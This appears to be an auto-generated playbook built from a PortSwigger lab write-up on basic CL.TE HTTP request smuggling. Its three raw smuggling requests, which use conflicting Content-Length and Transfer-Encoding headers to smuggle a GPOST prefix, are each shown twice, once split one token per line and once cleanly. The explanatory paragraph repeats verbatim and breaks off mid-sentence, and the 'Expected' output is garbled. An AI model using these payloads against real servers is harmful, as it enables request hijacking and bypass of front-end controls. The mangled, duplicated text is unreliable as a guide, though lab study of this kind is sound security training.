# siunam's Website

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FD41E11748D2B38A`
> Repository: url/siunam321-github-io-f6cbb82d54
> Original path: https://siunam321.github.io/ctf/portswigger-labs/HTTP-Request-Smuggling/smuggling-1/
> Source: https://siunam321.github.io/ctf/portswigger-labs/HTTP-Request-Smuggling/smuggling-1/
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP request smuggling, basic CL.TE vulnerability! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP request smuggling, basic CL.TE vulnerability! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for HTTP request smuggling, basic CL.TE vulnerability and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: Burp Suite HTTP history: In here, we can send this request to Burp Suite's Repeater, and try to smuggle a request using method GPOST: First, we can try to directly modify the method to GPOST: As you can see, the front-end server rejects requests that aren't using the GET or POST method. Now, we can try to smuggle a request that using GPOST in the back-end server. Using POST method and add 2 HTTP header: 1. Content-Length 2. Transfer-Encoding The Transfer-Encoding header can be used to

Documented artifact:
POST
 
/
 
HTTP
/
1.1

Host
:
 
0a3b0040037bbd6cc1086ccb0028004f.web-security-academy.net

Content-Length
:
 
3

Transfer-Encoding
:
 
chunked

5
GPOST
0

**Expected:** G
POST
 
/
 
HTTP
/
1.1

Origin
:
...
G
POST
 
/
 
HTTP
/
1.1

Origin
:
 
POST

### exploitation: Exploitation (command 2)

Home page: Burp Suite HTTP history: In here, we can send this request to Burp Suite's Repeater, and try to smuggle a request using method GPOST: First, we can try to directly modify the method to GPOST: As you can see, the front-end server rejects requests that aren't using the GET or POST method. Now, we can try to smuggle a request that using GPOST in the back-end server. Using POST method and add 2 HTTP header: 1. Content-Length 2. Transfer-Encoding The Transfer-Encoding header can be used to

Documented artifact:
POST
 
/
 
HTTP
/
1.1

Host
:
 
0a3b0040037bbd6cc1086ccb0028004f.web-security-academy.net

Content-Length
:
 
10

Transfer-Encoding
:
 
chunked

0

GPOST

**Expected:** G
POST
 
/
 
HTTP
/
1.1

Origin
:
...
G
POST
 
/
 
HTTP
/
1.1

Origin
:
 
POST

### exploitation: Exploitation (command 3)

Home page: Burp Suite HTTP history: In here, we can send this request to Burp Suite's Repeater, and try to smuggle a request using method GPOST: First, we can try to directly modify the method to GPOST: As you can see, the front-end server rejects requests that aren't using the GET or POST method. Now, we can try to smuggle a request that using GPOST in the back-end server. Using POST method and add 2 HTTP header: 1. Content-Length 2. Transfer-Encoding The Transfer-Encoding header can be used to

Documented artifact:
POST
 
/
 
HTTP
/
1.1

Host
:
 
0a3b0040037bbd6cc1086ccb0028004f.web-security-academy.net

Content-Length
:
 
31

Transfer-Encoding
:
 
chunked

0

GPOST / HTTP/1.1
Origin:

**Expected:** G
POST
 
/
 
HTTP
/
1.1

Origin
:
...
G
POST
 
/
 
HTTP
/
1.1

Origin
:
 
POST

### exploitation: Exploitation

Home page: Burp Suite HTTP history: In here, we can send this request to Burp Suite's Repeater, and try to smuggle a request using method GPOST: First, we can try to directly modify the method to GPOST: As you can see, the front-end server rejects requests that aren't using the GET or POST method. Now, we can try to smuggle a request that using GPOST in the back-end server. Using POST method and add 2 HTTP header: 1. Content-Length 2. Transfer-Encoding The Transfer-Encoding header can be used to

Documented artifact:
POST / HTTP/1.1
Host: 0a3b0040037bbd6cc1086ccb0028004f.web-security-academy.net
Content-Length: 3
Transfer-Encoding: chunked

5
GPOST
0

### exploitation: Exploitation (command 2)

Home page: Burp Suite HTTP history: In here, we can send this request to Burp Suite's Repeater, and try to smuggle a request using method GPOST: First, we can try to directly modify the method to GPOST: As you can see, the front-end server rejects requests that aren't using the GET or POST method. Now, we can try to smuggle a request that using GPOST in the back-end server. Using POST method and add 2 HTTP header: 1. Content-Length 2. Transfer-Encoding The Transfer-Encoding header can be used to

Documented artifact:
POST / HTTP/1.1
Host: 0a3b0040037bbd6cc1086ccb0028004f.web-security-academy.net
Content-Length: 10
Transfer-Encoding: chunked

0

GPOST

### exploitation: Exploitation (command 3)

Home page: Burp Suite HTTP history: In here, we can send this request to Burp Suite's Repeater, and try to smuggle a request using method GPOST: First, we can try to directly modify the method to GPOST: As you can see, the front-end server rejects requests that aren't using the GET or POST method. Now, we can try to smuggle a request that using GPOST in the back-end server. Using POST method and add 2 HTTP header: 1. Content-Length 2. Transfer-Encoding The Transfer-Encoding header can be used to

Documented artifact:
POST / HTTP/1.1
Host: 0a3b0040037bbd6cc1086ccb0028004f.web-security-academy.net
Content-Length: 31
Transfer-Encoding: chunked

0

GPOST / HTTP/1.1
Origin:

## Source

- Repository: `url/siunam321-github-io-f6cbb82d54`
- Path: `https://siunam321.github.io/ctf/portswigger-labs/HTTP-Request-Smuggling/smuggling-1/`
- Commit: ``
- URL: https://siunam321.github.io/ctf/portswigger-labs/HTTP-Request-Smuggling/smuggling-1/
- Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
